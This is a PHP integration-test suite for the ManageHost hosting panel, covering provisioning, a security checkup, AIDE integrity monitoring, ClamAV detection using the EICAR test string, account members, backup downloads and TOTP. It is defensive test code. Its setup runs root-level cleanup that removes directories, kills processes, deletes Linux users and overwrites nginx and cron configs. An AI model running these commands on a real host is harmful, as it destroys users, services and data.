<?php
declare(strict_types=1);

use ManageHost\Alerts\WebPushCrypto as C;

/**
 * End-to-end worker tests against the real system: useradd, nginx -t,
 * php-fpm -t and MySQL/Percona. Cloudflare is faked. Opt-in only:
 *   sudo MH_TEST_INTEGRATION=1 php tests/run.php
 * WARNING: modifies /etc/nginx and creates Linux users. Use a throwaway VM/container.
 */

use ManageHost\Core\Config;
use ManageHost\Core\Database;
use ManageHost\Provisioning\System;
use ManageHost\Provisioning\Worker;
use ManageHost\Services\DatabaseService;
use ManageHost\Services\JobQueue;
use ManageHost\Services\SiteService;

if (getenv('MH_TEST_INTEGRATION') !== '1') {
    return;
}

/** Validates configs for real but doesn't need systemd to reload services. */
final class TestSystem extends System
{
    public function reloadService(string $service): void
    {
        $this->log("(test) reload {$service}");
    }
}

/** Pretends to be apt: records what would run, changes nothing on the test machine. */
final class AptTestSystem extends System
{
    /** @var list<string> */
    public static array $ran = [];

    public function run(array $command, bool $check = true, ?string $stdinFile = null, ?array $env = null): array
    {
        if (in_array($command[0], ['apt-get', 'apt', 'shutdown'], true)) {
            self::$ran[] = implode(' ', $command);
            $this->log('(test) ' . implode(' ', $command));
            if ($command[0] === 'apt' && ($command[1] ?? '') === 'list') {
                return [0, "Listing... Done\nopenssl/noble-updates,noble-security 3.0.13-0ubuntu3.4 amd64 [upgradable from: 3.0.13-0ubuntu3.1]\nnginx/noble-updates 1.24.0-2ubuntu7.1 amd64 [upgradable from: 1.24.0-2ubuntu7]\n"];
            }
            return [0, ''];
        }
        return parent::run($command, $check, $stdinFile, $env);
    }

    public function reloadService(string $service): void
    {
        $this->log("(test) reload {$service}");
    }
}

final class Itest
{
    public static Database $db;
    public static FakeCloudflare $cf;
    public static Worker $worker;
    public static JobQueue $queue;
    public static PDO $root;
    public static string $php;
    public static array $admin;
    public static array $alice;
    public static array $bob;

    public static function setUp(): void
    {
        $base = '/srv/mh-test';
        // Network storage binds from an earlier run: unmount before deleting anything.
        exec("awk '{print $5}' /proc/self/mountinfo | grep '^/srv/mh-test/' | sort -r | xargs -r -n1 umount -l 2>/dev/null");
        exec('rm -rf ' . escapeshellarg($base));
        self::$php = PHP_MAJOR_VERSION . '.' . PHP_MINOR_VERSION;
        Config::set([
            'app' => ['panel_domain' => 'panel.platform.test'],
            'server' => ['ipv4' => '192.0.2.10', 'ipv6' => '2001:db8::10'],
            'php' => ['versions' => [self::$php], 'max_children' => 4],
            'cloudflare' => ['authenticated_origin_pulls' => true],
            'backups' => [
                'enabled' => (bool) getenv('MH_TEST_S3'),
                'prefix' => 'itest',
                'retention_days' => 14,
                'encryption_key' => \ManageHost\Backup\Encryptor::generateKey(),
                's3' => ['endpoint' => (string) getenv('MH_TEST_S3'), 'region' => 'us-east-1', 'bucket' => 'mh-test', 'access_key' => 'testing', 'secret_key' => 'testing', 'path_style' => true],
            ],
            'paths' => [
                'ssh_keys' => '/etc/ssh/managehost_keys',
                'sites_root' => "{$base}/sites",
                'nginx_sites' => '/etc/nginx/managehost/sites',
                'ssl' => "{$base}/ssl",
                'backups' => "{$base}/backups",
                'downloads' => "{$base}/downloads",
                'exports' => "{$base}/exports",
                'export_staging' => "{$base}/export-staging",
                'incidents' => "{$base}/incidents",
                'htpasswd' => "{$base}/htpasswd",
                'node_key' => "{$base}/keys/node.key",
                'otel_key' => "{$base}/keys/otel.key",
                'vault_key' => "{$base}/keys/vault.key",
                'vault_pub' => "{$base}/keys/vault.pub",
                'run' => "{$base}/run",
                'repo_cache' => "{$base}/repos-cache",
                'php_bins' => "{$base}/php-bins",
                'known_hosts' => "{$base}/known_hosts",
                'metrics_state' => "{$base}/metrics-state",
            ],
            'node' => ['server_id' => 1, 'role' => 'control'],
            'deploy' => ['allow_local_repos' => true],
            // The test "export" is a plain directory, not a real NFS mount.
            'storage' => ['require_mount' => false],
            'db' => ['name' => 'managehost_itest'],
        ]);

        // nginx base config exactly as the installer writes it.
        $tpl = dirname(MH_ROOT) . '/installer/templates';
        @mkdir('/etc/nginx/managehost/sites', 0755, true);
        @mkdir('/etc/nginx/managehost/snippets', 0755, true);
        @mkdir($base, 0755, true);
        @mkdir("{$base}/ssl", 0700, true);
        @unlink('/etc/nginx/sites-enabled/default');
        copy("{$tpl}/nginx-managehost.conf", '/etc/nginx/conf.d/managehost.conf');
        copy("{$tpl}/nginx-default.conf", '/etc/nginx/managehost/default.conf');
        copy("{$tpl}/security-headers.conf", '/etc/nginx/managehost/snippets/security-headers.conf');
        file_put_contents('/etc/nginx/managehost/tls.conf', "ssl_ecdh_curve X25519:prime256v1:secp384r1;\n");
        file_put_contents('/etc/nginx/managehost/compression.conf', "# gzip only (installer: configure_compression)\n");
        file_put_contents('/etc/nginx/managehost/probe-throttle.map', "# none\n");
        @mkdir('/var/log/managehost-probe', 0750, true);
        @mkdir('/var/log/managehost-otel', 0750, true);
        file_put_contents('/etc/nginx/managehost/cloudflare-realip.conf', "set_real_ip_from 173.245.48.0/20;\nreal_ip_header CF-Connecting-IP;\n");
        array_map('unlink', glob('/etc/nginx/managehost/sites/*.conf') ?: []);
        // The WAF wired in as the installer does, when ModSecurity is installed here.
        @mkdir('/etc/managehost-waf/sites', 0755, true);
        array_map('unlink', glob('/etc/managehost-waf/sites/*.conf') ?: []);
        if (is_file('/usr/lib/nginx/modules/ngx_http_modsecurity_module.so') && is_dir('/usr/share/modsecurity-crs/rules') && is_file('/etc/nginx/modules-enabled/50-mod-http-modsecurity.conf')) {
            copy("{$tpl}/modsecurity-managehost.conf", '/etc/managehost-waf/main.conf');
            copy("{$tpl}/modsecurity-crs-setup.conf", '/etc/managehost-waf/crs-setup.conf');
            exec('install -d -m 0750 -o www-data -g adm /var/log/managehost-waf && install -m 0640 -o www-data -g adm /dev/null /var/log/managehost-waf/audit.log');
            // An nginx left running by an earlier run keeps writing to the old (deleted) audit log: a reload
            // doesn't reopen it. Stop it; the tests start it again with this run's config.
            exec('pgrep -x nginx >/dev/null && nginx -s stop; sleep 1');
            file_put_contents('/etc/nginx/managehost/waf-http.conf', "modsecurity_rules_file /etc/managehost-waf/main.conf;\n");
        } else {
            file_put_contents('/etc/nginx/managehost/waf-http.conf', "# WAF unavailable\n");
        }
        // A stand-in for Cloudflare's origin-pull CA.
        $k = openssl_pkey_new(['private_key_type' => OPENSSL_KEYTYPE_EC, 'curve_name' => 'prime256v1']);
        openssl_x509_export(openssl_csr_sign(openssl_csr_new(['commonName' => 'origin-pull'], $k), null, $k, 1), $pem);
        file_put_contents("{$base}/ssl/cloudflare-origin-pull-ca.pem", $pem);

        self::$root = Database::connect('', 0, null, 'root', '', '/var/run/mysqld/mysqld.sock')->pdo();
        self::$root->exec('DROP DATABASE IF EXISTS managehost_itest');
        self::$root->exec('CREATE DATABASE managehost_itest');
        foreach (['u2_shop', 'u2_store', 'u3_blog', 'u3_desk', 'u2_wp', 'u3_wp', 'u3_old', 'u3_imp'] as $leftover) {
            self::$root->exec("DROP DATABASE IF EXISTS `{$leftover}`");
            self::$root->exec("DROP USER IF EXISTS '{$leftover}'@'localhost', '{$leftover}'@'127.0.0.1'");
        }
        // Temporary import users left by an interrupted run.
        foreach (self::$root->query("SELECT user, host FROM mysql.user WHERE user LIKE 'mh\\_imp\\_%'")->fetchAll(\PDO::FETCH_NUM) as [$u, $h]) {
            self::$root->exec("DROP USER IF EXISTS '{$u}'@'{$h}'");
        }
        self::$db = Database::connect('', 0, 'managehost_itest', 'root', '', '/var/run/mysqld/mysqld.sock');
        Database::setConnection(self::$db);
        self::$db->pdo()->exec('CREATE TABLE migrations (name VARCHAR(190) PRIMARY KEY, applied_at DATETIME NOT NULL) ENGINE=InnoDB');
        foreach (glob(MH_ROOT . '/migrations/*.sql') as $file) {
            $sql = (string) preg_replace('/^\s*--.*$/m', '', (string) file_get_contents($file));
            foreach (array_filter(array_map('trim', explode(';', $sql))) as $stmt) {
                self::$db->pdo()->exec($stmt);
            }
        }
        foreach (['admin' => 'admin', 'alice' => 'customer', 'bob' => 'customer'] as $name => $role) {
            $id = self::$db->insert('users', ['name' => $name, 'email' => "{$name}@example.test", 'password_hash' => 'x', 'role' => $role, 'created_at' => gmdate('Y-m-d H:i:s')]);
            self::${$name} = self::$db->first('SELECT * FROM users WHERE id = ?', [$id]);
        }
        // Clean up after earlier runs: services first (running processes block userdel), then users, pools and vhosts.
        array_map('unlink', glob('/etc/supervisor/conf.d/managehost-*.conf') ?: []);
        exec('supervisorctl update >/dev/null 2>&1');
        exec("getent passwd | grep -o '^mh_site[0-9]*' | xargs -r -n1 pkill -KILL -u 2>/dev/null; sleep 1");
        exec("getent passwd | grep -o '^mh_site[0-9]*' | xargs -r -n1 userdel -r 2>/dev/null");
        exec("getent group | grep -o '^mh_site[0-9]*' | xargs -r -n1 groupdel 2>/dev/null");
        array_map('unlink', glob('/etc/php/*/fpm/pool.d/managehost-mh_site*.conf') ?: []);
        if (!is_readable('/proc/net/if_inet6')) {
            // Container without IPv6: mirror what the installer does.
            file_put_contents('/etc/nginx/managehost/default.conf', preg_replace('/^\s*listen \[::\].*\n/m', '', (string) file_get_contents('/etc/nginx/managehost/default.conf')));
        }

        if ($endpoint = getenv('MH_TEST_S3')) {
            // Fresh S3 test servers start empty: create the bucket the backup tests use.
            $s3 = new \ManageHost\Backup\S3Client($endpoint, 'us-east-1', 'mh-test', 'testing', 'testing', true);
            $headers = $s3->sign('PUT', '', [], [], hash('sha256', ''));
            $ch = curl_init("{$endpoint}/mh-test");
            curl_setopt_array($ch, [CURLOPT_CUSTOMREQUEST => 'PUT', CURLOPT_RETURNTRANSFER => true, CURLOPT_HTTPHEADER => array_map(fn ($k, $v) => "{$k}: {$v}", array_keys($headers), $headers)]);
            curl_exec($ch);
        }
        // Supervisor manages workers and Redis (the installer enables it as a service).
        // Stale site programs from an earlier run would stop supervisord from starting.
        array_map('unlink', glob('/etc/supervisor/conf.d/managehost-*.conf') ?: []);
        exec('pgrep -x supervisord >/dev/null || supervisord -c /etc/supervisor/supervisord.conf');
        array_map('unlink', glob('/etc/cron.d/managehost-*') ?: []);
        exec('supervisorctl update >/dev/null 2>&1');
        self::$cf = new FakeCloudflare();
        self::$queue = new JobQueue(self::$db);
        (new \ManageHost\Nodes\NodeManager(self::$db))->ensureLocalKeys();
        self::$worker = new Worker(self::$db, self::$queue, new TestSystem(), self::$cf->client(), self::$root, 1, true);
    }

    /** Run every queued job; return the last processed job row. */
    public static function work(): array
    {
        $last = null;
        while ($job = self::$worker->claim()) {
            ob_start();
            self::$worker->process($job);
            ob_end_clean();
            $last = self::$db->first('SELECT * FROM jobs WHERE id = ?', [$job['id']]);
        }
        return $last ?? throw new TestFailure('no job was queued');
    }

    public static function sites(): SiteService
    {
        return new SiteService(self::$db, self::$queue);
    }
}

test('integration: setup', fn () => Itest::setUp());

test('integration: the security checkup reports what needs fixing', function () {
    $db = Itest::$db;
    $now = time();
    $saved = \ManageHost\Core\Config::all();
    $admin = $db->insert('users', ['name' => 'No 2FA', 'email' => 'no2fa@example.test', 'password_hash' => 'x', 'role' => 'admin', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $customer = $db->insert('users', ['name' => 'Cust', 'email' => 'cust-login@example.test', 'password_hash' => 'x', 'role' => 'customer', 'portal_access' => 1, 'created_at' => gmdate('Y-m-d H:i:s')]);
    $db->update('servers', ['host_checks' => json_encode(['ssh_password' => 'yes', 'ssh_root' => 'prohibit-password', 'time_sync' => 'yes', 'firewall' => 'no', 'fail2ban' => 'yes']), 'host_checked_at' => gmdate('Y-m-d H:i:s')], 'id = 1');
    try {
        \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, ['backups' => ['enabled' => false], 'app' => ['session_lifetime' => 7200]]));
        $result = (new \ManageHost\Security\Checkup($db, $now))->run();
        $by = [];
        foreach ($result['sections'] as $section) {
            foreach ($section['checks'] as $c) {
                $by[$c['key']] = $c;
            }
        }
        assert_same('fail', $by['admin_2fa']['status']);
        assert_true(in_array('no2fa@example.test', $by['admin_2fa']['items'], true), 'names the admin');
        assert_same('warn', $by['customer_logins']['status']);
        assert_true(in_array('cust-login@example.test', $by['customer_logins']['items'], true));
        assert_same('warn', $by['session_idle']['status']);
        assert_same('fail', $by['backups_enabled']['status']);
        assert_same('fail', $by['firewall']['status']);
        assert_same('warn', $by['ssh_password']['status']);
        assert_same('ok', $by['ssh_root']['status']);
        assert_same('ok', $by['fail2ban']['status']);
        assert_same($result['counts']['fail'] + $result['counts']['warn'] + $result['counts']['ok'] + $result['counts']['info'], count($by));

        \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, ['backups' => ['enabled' => true], 'app' => ['session_lifetime' => 900]]));
        $by = [];
        foreach ((new \ManageHost\Security\Checkup($db, $now))->run()['sections'] as $section) {
            foreach ($section['checks'] as $c) {
                $by[$c['key']] = $c;
            }
        }
        assert_same('ok', $by['session_idle']['status']);
        assert_true(isset($by['site_backups_recent'], $by['backups_encrypted']), 'backup checks run once backups are on');
    } finally {
        \ManageHost\Core\Config::set($saved);
        $db->query('DELETE FROM users WHERE id IN (?, ?)', [$admin, $customer]);
        $db->update('servers', ['host_checks' => null, 'host_checked_at' => null], 'id = 1');
    }
});

test('integration: AIDE reports unexpected file changes until accepted, and ClamAV finds malware in sites\' files', function () {
    $saved = \ManageHost\Core\Config::all();
    $base = '/srv/mh-test/hostscan-' . bin2hex(random_bytes(3));
    mkdir("{$base}/watched/bin", 0755, true);
    mkdir("{$base}/sites/shop_a1/current", 0755, true);
    mkdir("{$base}/sites/blog_b2/shared", 0755, true);
    mkdir("{$base}/clamav", 0755, true);
    file_put_contents("{$base}/watched/bin/tool", "#!/bin/sh\necho ok\n");
    file_put_contents("{$base}/watched/app.conf", "a = 1\n");
    $conf = str_replace(['{{STATE}}', '{{INSTALL_DIR}}'], ["{$base}/integrity", "{$base}/watched"], (string) file_get_contents(dirname(__DIR__, 2) . '/installer/templates/security/aide.conf'));
    // Watch only the scratch directory here (the real config covers the whole system).
    $conf = preg_replace('#^/(boot|etc|usr/bin|usr/sbin|usr/lib|usr/libexec|usr/local|root/\.ssh) MH$#m', '', $conf);
    file_put_contents("{$base}/aide.conf", $conf);
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    file_put_contents("{$base}/clamav/test.hdb", md5($eicar) . ':' . strlen($eicar) . ":Eicar-Test-Signature\n");
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, [
        'paths' => ['integrity' => "{$base}/integrity", 'integrity_managed' => "{$base}/watched/", 'aide_conf' => "{$base}/aide.conf", 'malware' => "{$base}/malware", 'clamav_db' => "{$base}/clamav"],
        'security' => ['malware_min_memory_mb' => 1],
    ]));
    $system = new \ManageHost\Provisioning\System();
    try {
        assert_true(\ManageHost\Security\Integrity::available(), 'AIDE is installed in the test container');
        $integrity = new \ManageHost\Security\Integrity($system);
        $first = $integrity->check();
        assert_same('clean', $first['status'], 'the first check takes the baseline');
        assert_same('first baseline', $first['baseline_reason']);
        assert_true(is_file("{$base}/integrity/aide.db") && is_file("{$base}/integrity/dpkg-baseline.json"));

        file_put_contents("{$base}/watched/app.conf", "a = 2\n");
        file_put_contents("{$base}/watched/bin/dropper", "#!/bin/sh\n");
        $r = $integrity->check();
        assert_same('changed', $r['status']);
        assert_same(["{$base}/watched/app.conf"], $r['changed']);
        assert_same(["{$base}/watched/bin/dropper"], $r['added']);
        assert_same([], $r['packages'], 'packaged files that already differed at the baseline aren\'t reported');
        $checks = \ManageHost\Security\HostChecks::integrity(\ManageHost\Security\Integrity::status());
        assert_same('changed', $checks['integrity']);
        assert_true(str_contains($checks['integrity_detail'], 'dropper'));

        // apt running since the baseline doesn't excuse files no package owns.
        touch('/var/log/dpkg.log');
        assert_same(["{$base}/watched/bin/dropper"], $integrity->check()['added'], 'still reported after package activity');

        $integrity->accept('test: expected change');
        assert_same('clean', \ManageHost\Security\Integrity::status()['status']);
        assert_true(str_contains((string) file_get_contents("{$base}/integrity/history.log"), 'test: expected change'));

        // The panel rewriting its own files (a site's WAF rules) isn't a finding; anyone else editing them is.
        $system->writeFile("{$base}/watched/app.conf", "a = 3 (rewritten by a job)\n", 0644);
        $system->writeFile("{$base}/watched/new-site.conf", "rules\n", 0644);
        $r = $integrity->check();
        assert_same('clean', $r['status'], json_encode($r));
        assert_same(2, $r['accepted_managed']);
        file_put_contents("{$base}/watched/new-site.conf", "rules\nSecRuleEngine Off\n");
        $system->removeFile("{$base}/watched/app.conf");
        $r = $integrity->check();
        assert_same(["{$base}/watched/new-site.conf"], $r['added'], 'edited after the panel wrote it: reported');
        assert_same([], $r['removed'], 'removed by the panel: explained');
        $integrity->accept('test: managed files');
        assert_same([], \ManageHost\Security\Integrity::managed(), 'a new baseline starts the record again');

        // ClamAV over the sites' files.
        assert_true(\ManageHost\Security\Malware::available(), 'ClamAV is installed in the test container');
        assert_same('current', \ManageHost\Security\Malware::signatures());
        file_put_contents("{$base}/sites/shop_a1/current/index.php", "<?php echo 'hello';\n");
        file_put_contents("{$base}/sites/blog_b2/shared/upload.txt", $eicar);
        touch("{$base}/sites/shop_a1/current/index.php", time() - 7200);
        touch("{$base}/sites/blog_b2/shared/upload.txt", time() - 7200);
        $malware = new \ManageHost\Security\Malware($system);
        $scan = $malware->scan(false, "{$base}/sites");
        assert_true($scan['full'], 'the first scan is a full one');
        assert_same('found', $scan['status']);
        assert_same([['path' => "{$base}/sites/blog_b2/shared/upload.txt", 'signature' => 'Eicar-Test-Signature.UNOFFICIAL']], $scan['found']);
        assert_same('blog_b2', \ManageHost\Security\Malware::siteOf($scan['found'][0]['path'], "{$base}/sites"));
        assert_true(is_file("{$base}/sites/blog_b2/shared/upload.txt"), 'nothing is deleted');

        // The next daily scan only reads changed files, but keeps reporting the finding.
        $again = $malware->scan(false, "{$base}/sites");
        assert_true(!$again['full']);
        assert_same(0, $again['files'], 'nothing changed since');
        assert_same('found', $again['status'], 'the earlier finding is still reported');

        // A false positive, once checked, is ignored while the file stays the same.
        $malware->ignore("{$base}/sites/blog_b2/shared/upload.txt", 'itest');
        assert_same('clean', \ManageHost\Security\Malware::status()['status']);
        file_put_contents("{$base}/sites/blog_b2/shared/upload.txt", $eicar . "\n");
        touch("{$base}/sites/blog_b2/shared/upload.txt", time() + 5);
        assert_same([], $malware->scan(false, "{$base}/sites")['found'], 'a changed file no longer matches the hash signature');
        file_put_contents("{$base}/sites/shop_a1/current/shell.txt", $eicar);
        assert_same('found', $malware->scan(true, "{$base}/sites")['status'], 'a new copy elsewhere is reported');

        // Not enough memory: skipped, and said so.
        \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge(\ManageHost\Core\Config::all(), ['security' => ['malware_min_memory_mb' => 10_000_000]]));
        $skipped = $malware->scan(false, "{$base}/sites");
        assert_same('skipped', $skipped['status']);
        assert_same('found', \ManageHost\Security\HostChecks::malware($skipped, 'current')['malware'], 'a skipped scan still reports what was found before');

        // The checkup and the alerts read what servers report.
        $host = ['malware' => 'found', 'malware_detail' => "1 file(s): {$base}/sites/shop_a1/current/shell.txt (Eicar)", 'integrity' => 'changed', 'integrity_detail' => '1 added: /usr/local/bin/x', 'auditd' => 'yes', 'audit_rules' => 'yes', 'av_signatures' => 'current'];
        $old = Itest::$db->scalar('SELECT host_checks FROM servers WHERE id = 1');
        Itest::$db->update('servers', ['host_checks' => json_encode($host)], 'id = 1');
        $alerts = (new \ManageHost\Alerts\Alerts(Itest::$db))->conditions(time());
        $keys = array_column($alerts, 'severity', 'key');
        assert_same('critical', $keys['server.malware:1'] ?? null);
        assert_same('warning', $keys['server.integrity:1'] ?? null);
        $checkup = (new \ManageHost\Security\Checkup(Itest::$db))->run();
        $all = array_merge(...array_column($checkup['sections'], 'checks'));
        $byKey = array_column($all, null, 'key');
        assert_same('fail', $byKey['malware']['status']);
        assert_true(str_contains(implode(' ', $byKey['malware']['items']), 'shell.txt'), 'the finding is listed');
        assert_same('warn', $byKey['integrity']['status']);
        assert_same('ok', $byKey['auditd']['status']);
        Itest::$db->update('servers', ['host_checks' => $old], 'id = 1');
    } finally {
        \ManageHost\Core\Config::set($saved);
        exec('rm -rf ' . escapeshellarg($base));
    }
});

test('integration: a customer can have several people, each signing in as themselves', function () {
    $db = Itest::$db;
    $now = gmdate('Y-m-d H:i:s');
    $scouts = $db->insert('users', ['name' => 'Group Leader', 'company' => '1st Test Scouts', 'email' => 'leader@scouts.test', 'password_hash' => \ManageHost\Core\Auth::hash('correct horse battery'), 'role' => 'customer', 'portal_access' => 1, 'max_sites' => 3, 'created_at' => $now]);
    $other = $db->insert('users', ['name' => 'Other', 'email' => 'other@cust.test', 'password_hash' => 'x', 'role' => 'customer', 'created_at' => $now]);
    $member = $db->insert('users', ['name' => 'Assistant Leader', 'email' => 'assistant@scouts.test', 'password_hash' => \ManageHost\Core\Auth::hash('another long password'), 'role' => 'member', 'account_id' => $scouts, 'portal_access' => 1, 'view_only' => 1, 'created_at' => $now]);
    $own = $db->insert('zones', ['name' => 'scouts-members.test', 'cf_zone_id' => 'cf-scouts-members', 'user_id' => $scouts, 'status' => 'active', 'created_at' => $now]);
    $theirs = $db->insert('zones', ['name' => 'other-members.test', 'cf_zone_id' => 'cf-other-members', 'user_id' => $other, 'status' => 'active', 'created_at' => $now]);
    try {
        $_SESSION = [];
        $row = \ManageHost\Core\Auth::attempt('assistant@scouts.test', 'another long password', '127.0.0.1');
        assert_true($row !== null, 'the member signs in with their own password');
        \ManageHost\Core\Auth::login($row, false);
        $u = \ManageHost\Core\Auth::user();
        assert_same('customer', $u['role'], 'treated as a customer');
        assert_same(true, $u['member'] ?? false);
        assert_same($member, $u['id'], 'audit and sessions are theirs');
        assert_same($scouts, \ManageHost\Core\Auth::accountId(), 'works on the account');
        assert_same(3, (int) $u['max_sites'], 'the account\'s limits apply');
        assert_same(true, \ManageHost\Core\Auth::viewOnly(), 'their own view-only setting');
        assert_same($own, (int) \ManageHost\Core\Access::zone($own)['id'], 'sees the account\'s zone');
        assert_throws(\ManageHost\Core\HttpException::class, fn () => \ManageHost\Core\Access::zone($theirs));
        [$where, $params] = \ManageHost\Core\Access::scope('z.user_id');
        assert_same([$own], array_map('intval', array_column($db->all("SELECT z.id FROM zones z WHERE {$where} AND z.name LIKE '%-members.test'", $params), 'id')), 'lists are the account\'s');

        // The members never show up as customers of their own.
        assert_true(!$db->scalar("SELECT 1 FROM users WHERE role = 'customer' AND id = ?", [$member]));

        // Deactivating the customer signs every member out and stops new sign-ins.
        $db->update('users', ['is_active' => 0], 'id = ?', [$scouts]);
        \ManageHost\Core\Auth::forget();
        assert_same(null, \ManageHost\Core\Auth::user(), 'signed out with the account');
        assert_same(null, \ManageHost\Core\Auth::attempt('assistant@scouts.test', 'another long password', '127.0.0.1'), 'cannot sign in while the account is inactive');
        $db->update('users', ['is_active' => 1], 'id = ?', [$scouts]);

        // Removing the customer removes its people.
        $db->query('DELETE FROM zones WHERE id IN (?, ?)', [$own, $theirs]);
        $db->query('DELETE FROM users WHERE id = ?', [$scouts]);
        assert_same(false, (bool) $db->scalar('SELECT 1 FROM users WHERE id = ?', [$member]), 'members go with the account');
    } finally {
        $_SESSION = [];
        \ManageHost\Core\Auth::forget();
        $db->query('DELETE FROM login_attempts WHERE email LIKE ?', ['%@scouts.test']);
        $db->query('DELETE FROM zones WHERE id IN (?, ?)', [$own, $theirs]);
        $db->query('DELETE FROM users WHERE id IN (?, ?, ?)', [$member, $scouts, $other]);
    }
});

test('integration: a backup can be prepared, downloaded by its account until it expires, and never by others', function () {
    $db = Itest::$db;
    $now = gmdate('Y-m-d H:i:s');
    $owner = $db->insert('users', ['name' => 'Owner', 'company' => 'Download Scouts', 'email' => 'owner@dl.test', 'password_hash' => 'x', 'role' => 'customer', 'portal_access' => 1, 'created_at' => $now]);
    $member = $db->insert('users', ['name' => 'Helper', 'email' => 'helper@dl.test', 'password_hash' => 'x', 'role' => 'member', 'account_id' => $owner, 'portal_access' => 1, 'created_at' => $now]);
    $stranger = $db->insert('users', ['name' => 'Stranger', 'email' => 'stranger@dl.test', 'password_hash' => 'x', 'role' => 'customer', 'portal_access' => 1, 'created_at' => $now]);
    $site = $db->insert('sites', ['user_id' => $owner, 'domain' => 'download-scouts.test', 'php_version' => '8.4', 'status' => 'active', 'created_at' => $now]);
    $backup = $db->insert('backups', ['site_id' => $site, 'kind' => 'site', 'label' => 'download-scouts.test', 'status' => 'done', 'scope' => 'full', 'encrypted' => 1, 'storage_key' => 'x/y.tar.mhenc', 'started_at' => '2026-12-01 03:30:00', 'finished_at' => $now]);
    $downloads = new \ManageHost\Backup\BackupDownloads($db);
    $jobs = new JobQueue($db);
    try {
        $siteRow = $db->first('SELECT * FROM sites WHERE id = ?', [$site]);
        $backupRow = $db->first('SELECT * FROM backups WHERE id = ?', [$backup]);
        $id = $downloads->request($backupRow, $siteRow, $member, $jobs);
        assert_same($id, $downloads->request($backupRow, $siteRow, $member, $jobs), 'asking twice reuses the one being prepared');
        $job = $db->first("SELECT * FROM jobs WHERE type = 'backup.prepare_download' ORDER BY id DESC LIMIT 1");
        assert_same(null, $job['server_id'], 'prepared on the control server (it holds the key)');
        assert_same('download-scouts.test-backup-20261201-033000.tar', $db->scalar('SELECT filename FROM backup_downloads WHERE id = ?', [$id]));
        $db->query('DELETE FROM jobs WHERE id = ?', [$job['id']]);

        $tar = sys_get_temp_dir() . '/mh-dl-' . bin2hex(random_bytes(4)) . '.tar';
        file_put_contents($tar, 'backup bytes');
        $downloads->ready($id, $tar);
        $path = \ManageHost\Backup\BackupDownloads::path($id);
        assert_same('backup bytes', file_get_contents($path));
        assert_same('600', sprintf('%o', fileperms($path) & 0777), 'private to the panel');
        assert_true($downloads->available($id) !== null, 'ready to download');

        // Who may fetch it: the account's people, not another customer.
        $_SESSION = [];
        \ManageHost\Core\Auth::login($db->first('SELECT * FROM users WHERE id = ?', [$member]), false);
        assert_same($site, (int) \ManageHost\Core\Access::site($site)['id'], 'a member of the account can reach it');
        $_SESSION = [];
        \ManageHost\Core\Auth::forget();
        \ManageHost\Core\Auth::login($db->first('SELECT * FROM users WHERE id = ?', [$stranger]), false);
        assert_throws(\ManageHost\Core\HttpException::class, fn () => \ManageHost\Core\Access::site($site));

        // A file that is gone (e.g. after moving the platform) reads as expired.
        unlink($path);
        assert_same(null, $downloads->available($id));
        assert_same('expired', $db->scalar('SELECT status FROM backup_downloads WHERE id = ?', [$id]));

        // Expiry removes the file.
        $id2 = $downloads->request($backupRow, $siteRow, $member, $jobs);
        assert_true($id2 !== $id, 'a fresh request after expiry');
        file_put_contents($tar, 'again');
        $downloads->ready($id2, $tar);
        $db->update('backup_downloads', ['expires_at' => gmdate('Y-m-d H:i:s', time() - 60)], 'id = ?', [$id2]);
        assert_true($downloads->expire() >= 1);
        assert_true(!is_file(\ManageHost\Backup\BackupDownloads::path($id2)), 'expired file removed');
        assert_same('expired', $db->scalar('SELECT status FROM backup_downloads WHERE id = ?', [$id2]));

        // A backup that has gone: preparing fails cleanly.
        $id3 = $downloads->request($backupRow, $siteRow, $member, $jobs);
        $db->query('DELETE FROM backups WHERE id = ?', [$backup]);
        $s3 = \ManageHost\Backup\S3Client::fromConfig(['endpoint' => 'http://127.0.0.1:9', 'bucket' => 'mh-test', 'access_key' => 'a', 'secret_key' => 's']);
        (new \ManageHost\Backup\BackupManager($db, new TestSystem(), new \ManageHost\Backup\DirectStore($db, $s3), null))->prepareDownload($id3);
        assert_same(['failed', 'The backup no longer exists.'], array_values($db->first('SELECT status, error FROM backup_downloads WHERE id = ?', [$id3])));
    } finally {
        $_SESSION = [];
        \ManageHost\Core\Auth::forget();
        $db->query("DELETE FROM jobs WHERE type = 'backup.prepare_download'");
        $db->query('DELETE FROM backup_downloads WHERE site_id = ?', [$site]);
        $db->query('DELETE FROM backups WHERE site_id = ?', [$site]);
        $db->query('DELETE FROM sites WHERE id = ?', [$site]);
        $db->query('DELETE FROM users WHERE id IN (?, ?, ?)', [$member, $owner, $stranger]);
    }
});

test('integration: an authenticator code works once, and a password change signs out other sessions', function () {
    $db = Itest::$db;
    $secret = \ManageHost\Core\Totp::generateSecret();
    $id = $db->insert('users', ['name' => 'Hygiene', 'email' => 'hygiene@example.test', 'password_hash' => 'x', 'role' => 'admin', 'totp_secret' => $secret, 'created_at' => gmdate('Y-m-d H:i:s')]);
    $code = \ManageHost\Core\Totp::code($secret);
    assert_true(\ManageHost\Core\Auth::useTotp($id, $secret, $code), 'first use accepted');
    assert_true(!\ManageHost\Core\Auth::useTotp($id, $secret, $code), 'the same code is refused the second time');
    assert_true(!\ManageHost\Core\Auth::useTotp($id, $secret, \ManageHost\Core\Totp::code($secret, time() - 30)), 'an older code is refused too');

    $_SESSION = [];
    \ManageHost\Core\Auth::login($db->first('SELECT * FROM users WHERE id = ?', [$id]), false);
    assert_same($id, \ManageHost\Core\Auth::user()['id'] ?? null, 'signed in');
    $other = $_SESSION; // another browser, same account
    \ManageHost\Core\Auth::endOtherSessions($id); // e.g. the password changed in this one
    assert_same($id, \ManageHost\Core\Auth::user()['id'] ?? null, 'the session that made the change carries on');
    $_SESSION = $other;
    \ManageHost\Core\Auth::forget();
    assert_same(null, \ManageHost\Core\Auth::user(), 'the other session is signed out');
    $_SESSION = [];
    \ManageHost\Core\Auth::forget();
    $db->query('DELETE FROM users WHERE id = ?', [$id]);
});

test('integration: site.create provisions user, pool, zone, DNS, Origin cert and vhost', function () {
    $id = Itest::sites()->create(Itest::$alice, 'alice-shop.test', Itest::$php, true, (int) Itest::$alice['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], "job log:\n" . $job['log']);
